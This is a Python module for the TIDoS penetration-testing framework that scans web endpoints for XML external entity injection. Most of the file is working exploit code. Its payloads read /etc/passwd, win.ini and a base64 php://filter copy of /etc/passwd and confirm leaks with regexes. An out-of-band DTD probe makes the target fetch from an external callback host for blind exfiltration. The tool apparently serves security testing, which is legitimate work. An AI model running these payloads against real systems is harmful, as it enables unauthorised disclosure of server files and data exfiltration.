#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
#-:-:-:-:-:-:-:-:-:-:-:-:#
#    TIDoS Framework     #
#-:-:-:-:-:-:-:-:-:-:-:-:#

# This module requires TIDoS Framework
# https://github.com/0xInfection/TIDoS-Framework

"""XML external entity (XXE) injection scanner."""

from __future__ import annotations

import re
from urllib.parse import urljoin

from core.methods import inject
from core.methods import modkit as kit
from core.methods import webinj
from core.methods.print import pvln

info = ("Posts XML documents with an external entity to the target (PARAM, or the target URL) and "
        "checks whether the parser expands it: in-band local file reads (file:///etc/passwd and "
        "win.ini) whose content comes back in the response, and error-based disclosure. Set OOB to "
        "a callback host for blind/out-of-band XXE -- those probes are sent but can only be confirmed "
        "on your own listener. Only in-band file reads are reported as confirmed.")
searchinfo = "XML External Entity (XXE)"
properties = {
    "PARAM": ["XML endpoint to test (path or URL); blank = the target URL", ""],
    "OOB": ["Out-of-band callback host for blind XXE (e.g. abc.oast.pro); sent, not verified", ""],
    **kit.AUTH_OPTIONS,
}

# (label, XML body, regex proving the entity was expanded)
PAYLOADS = [
    ("local file read (/etc/passwd)",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
     r"root:.*?:0:0:"),
    ("local file read (Windows win.ini)",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><r>&xxe;</r>',
     r"\[fonts\]|\[extensions\]"),
    ("PHP wrapper file read (base64 /etc/passwd)",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM '
     '"php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&xxe;</r>',
     r"cm9vdDp[48]"),   # base64 of "root:x" / "root:0" -- specific, no token false-positives
]
COMPILED = [(label, body, re.compile(rx)) for label, body, rx in PAYLOADS]

OOB_DTD = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % ext SYSTEM "http://{oob}/{m}.dtd"> %ext;]>'
           '<r>&send;</r>')
CONTROL = '<?xml version="1.0"?><r>ping</r>'


def _post(session, url: str, body: str):
    try:
        return session.post(url, data=body.encode(),
                            headers={"Content-Type": "application/xml"})
    except Exception:
        return None


def _endpoints(target) -> list[str]:
    spec = kit.option(properties, "PARAM", "XML endpoint (path or URL, blank = target)", "").strip()
    if not spec:
        return [kit.url(target)]
    if spec.startswith(("http://", "https://")):
        return [spec]
    return [urljoin(kit.url(target) + "/", spec.lstrip("/"))]


def xxe(target):
    pvln("xml ext. entity")
    record = kit.Recorder(target, kit.CRITICAL, "xxe")
    session = webinj.session(properties)
    oob = kit.option(properties, "OOB", "Out-of-band callback host (blank to skip)", "").strip().lstrip(".")

    findings = []
    for url in _endpoints(target):
        kit.info(f"Posting XML entities to {url} ...")
        base = inject.text(_post(session, url, CONTROL))
        for label, body, rx in COMPILED:
            resp = _post(session, url, body)
            got = inject.text(resp)
            m = rx.search(got or "")
            if m and not rx.search(base or ""):
                kit.found("XXE confirmed", f"{url} -- {label}")
                findings.append(f"{url} :> {label} (entity expanded: {m.group(0)[:60]!r})")
                break
        if oob:
            _post(session, url, OOB_DTD.format(oob=oob, m=inject.marker()))

    if oob:
        kit.info(f"Out-of-band probes sent to http://{oob}/ -- watch your listener "
                 "(blind XXE cannot be confirmed from here).")
    if findings:
        kit.good(f"{len(findings)} finding(s):")
        for f in findings:
            kit.bullet(f)
        record(findings)
    else:
        kit.bad("No XML external entity injection found.")
        record("No XML external entity injection found.")
    return findings


def attack(target):
    xxe(target)
